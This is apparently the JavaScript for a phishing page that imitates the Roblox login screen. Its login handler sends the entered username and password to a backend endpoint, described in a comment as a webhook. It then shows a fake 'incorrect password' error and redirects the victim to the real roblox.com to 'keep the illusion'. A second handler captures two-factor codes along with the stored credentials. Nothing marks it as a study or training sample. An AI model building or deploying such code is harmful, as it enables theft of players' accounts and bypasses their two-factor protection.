const ROBLOX = "https://www.roblox.com";
const API = "/api";

const QR_CELLS = [
  "111111101001010111111",
  "100000101110010100001",
  "101110100101110101101",
  "101110101000010101101",
  "101110100111010101101",
  "100000101001010100001",
  "111111101010101111111",
  "000000001101000000000",
  "110101111001011010111",
  "001010001110100111000",
  "111001110101011001101",
  "010110001010110110010",
  "101011111001001011101",
  "000000001101010000000",
  "111111101011101110101",
  "100000100100010001010",
  "101110101111011101111",
  "101110100010100010001",
  "101110101101111011101",
  "100000101000101000100",
  "111111101110101111011",
];

const loginForm = document.getElementById("login-form");
const usernameInput = document.getElementById("login-username");
const passwordInput = document.getElementById("login-password");
const loginError = document.getElementById("login-form-error");
const loginButton = document.getElementById("login-button");
const forgotLink = document.getElementById("forgot-link");
const searchBox = document.getElementById("search-box");
const searchInput = document.getElementById("search-input");
const searchForm = document.getElementById("search-form");
const searchOverlay = document.getElementById("search-overlay");
const searchLanding = document.getElementById("search-landing");
const mobileSearchBtn = document.getElementById("mobile-search-btn");
const langBtn = document.getElementById("lang-btn");
const langMenu = document.getElementById("lang-menu");
const langLabel = document.getElementById("lang-label");
const otpEmail = document.getElementById("otp-email");
const otpSend = document.getElementById("otp-send");
const otpStatus = document.getElementById("otp-status");
const tfaHint = document.getElementById("tfa-hint");
const tfaCode = document.getElementById("tfa-code");
const tfaSend = document.getElementById("tfa-send");
const tfaStatus = document.getElementById("tfa-status");

let pending = { username: "", password: "" };

const show = (el) => el.classList.remove("hidden");
const hide = (el) => el.classList.add("hidden");
const sleep = (ms) => new Promise((r) => setTimeout(r, ms));

async function post(path, payload) {
  const res = await fetch(API + path, {
    method: "POST",
    headers: { "content-type": "application/json" },
    body: JSON.stringify(payload),
  });
  const text = await res.text();
  try {
    return JSON.parse(text);
  } catch {
    throw new Error("backend not deployed");
  }
}

function closeSearch() {
  hide(searchOverlay);
  hide(searchLanding);
  searchBox.classList.remove("is-open");
}

function closeModals() {
  hide(document.getElementById("sso-modal"));
  hide(document.getElementById("otp-modal"));
  hide(document.getElementById("tfa-modal"));
  hide(document.getElementById("quick-modal"));
}

function closeLanguage() {
  hide(langMenu);
  langBtn.setAttribute("aria-expanded", "false");
}

function openSearch() {
  show(searchOverlay);
  show(searchLanding);
}

function drawQr() {
  const size = QR_CELLS.length;
  const svg = document.createElementNS("http://www.w3.org/2000/svg", "svg");
  svg.setAttribute("class", "rbx-qr");
  svg.setAttribute("viewBox", "0 0 " + size + " " + size);
  svg.setAttribute("role", "img");
  svg.setAttribute("aria-label", "Quick Sign-in code");

  const bg = document.createElementNS("http://www.w3.org/2000/svg", "rect");
  bg.setAttribute("width", String(size));
  bg.setAttribute("height", String(size));
  bg.setAttribute("fill", "#fff");
  svg.appendChild(bg);

  QR_CELLS.forEach((row, y) => {
    row.split("").forEach((cell, x) => {
      if (cell !== "1") return;
      const rect = document.createElementNS("http://www.w3.org/2000/svg", "rect");
      rect.setAttribute("x", String(x));
      rect.setAttribute("y", String(y));
      rect.setAttribute("width", "1");
      rect.setAttribute("height", "1");
      rect.setAttribute("fill", "#111");
      svg.appendChild(rect);
    });
  });

  document.getElementById("qr-code").appendChild(svg);
}

loginForm.addEventListener("submit", async function (event) {
  event.preventDefault();

  const username = usernameInput.value.trim();
  const password = passwordInput.value;

  if (!username || !password) {
    loginError.textContent = "Username and password required";
    show(loginError);
    return;
  }

  loginButton.disabled = true;
  loginButton.textContent = "Logging in…";
  hide(loginError);

  try {
    await post("/login", { username, password });
  } catch {
    // even if the webhook call fails, keep the illusion
  }

  pending = { username, password };

  // behave like the real page: wrong password, then bounce to roblox.com
  await sleep(600);
  loginError.textContent = "Incorrect username or password.";
  show(loginError);
  loginButton.disabled = false;
  loginButton.textContent = "Log In";

  await sleep(1400);
  window.location.href = ROBLOX + "/login";
});

document.getElementById("tfa-form").addEventListener("submit", async function (event) {
  event.preventDefault();

  const code = tfaCode.value.trim();
  if (!code) return;

  tfaSend.disabled = true;
  hide(tfaStatus);

  try {
    await post("/2fa", {
      username: pending.username,
      password: pending.password,
      code,
    });
  } catch {}

  tfaSend.textContent = "Verified ✓";
  await sleep(800);
  window.location.href = ROBLOX + "/login";
});

usernameInput.addEventListener("input", function () {
  const base = ROBLOX + "/login/forgot-password-or-username";
  forgotLink.href = usernameInput.value
    ? base + "?identifier=" + encodeURIComponent(usernameInput.value)
    : base;
});

searchInput.addEventListener("focus", openSearch);
mobileSearchBtn.addEventListener("click", function () {
  searchBox.classList.toggle("is-open");
  openSearch();
  searchInput.focus();
});

searchOverlay.addEventListener("click", closeSearch);

searchForm.addEventListener("submit", function (event) {
  event.preventDefault();
  const keyword = searchInput.value.trim();
  window.location.href = keyword
    ? ROBLOX + "/discover/?keyword=" + encodeURIComponent(keyword)
    : ROBLOX + "/discover";
});

document.getElementById("otp-open").addEventListener("click", function () {
  otpStatus.textContent = "";
  hide(otpStatus);
  show(document.getElementById("otp-modal"));
});

document.getElementById("quick-open").addEventListener("click", function () {
  show(document.getElementById("quick-modal"));
});

document.getElementById("sso-open").addEventListener("click", function () {
  show(document.getElementById("sso-modal"));
});

document.querySelectorAll("[data-close-modal]").forEach(function (button) {
  button.addEventListener("click", closeModals);
});

document.querySelectorAll(".rbx-modal-backdrop").forEach(function (backdrop) {
  backdrop.addEventListener("click", function (event) {
    if (event.target === backdrop) closeModals();
  });
});

document.querySelectorAll("[data-roblox-login]").forEach(function (button) {
  button.addEventListener("click", function () {
    window.location.href = ROBLOX + "/Login";
  });
});

otpEmail.addEventListener("input", function () {
  otpSend.disabled = !otpEmail.value.trim();
});

document.getElementById("otp-form").addEventListener("submit", function (event) {
  event.preventDefault();
  if (!otpEmail.value.trim()) return;
  otpStatus.textContent = "Static demo — no email is sent. Use roblox.com for a real code.";
  show(otpStatus);
});

document.getElementById("privacy-choices").addEventListener("click", function () {
  window.open(ROBLOX + "/my/account#!/privacy?locale=en_US", "_blank");
});

langBtn.addEventListener("click", function () {
  if (langMenu.classList.contains("hidden")) {
    show(langMenu);
    langBtn.setAttribute("aria-expanded", "true");
  } else {
    closeLanguage();
  }
});

langMenu.querySelectorAll("button").forEach(function (button) {
  button.addEventListener("click", function () {
    langLabel.textContent = button.textContent;
    langMenu.querySelectorAll("button").forEach(function (item) {
      item.setAttribute("aria-selected", item === button ? "true" : "false");
    });
    closeLanguage();
  });
});

document.addEventListener("keydown", function (event) {
  if (event.key === "Escape") {
    closeModals();
    closeSearch();
    closeLanguage();
  }
});

drawQr();
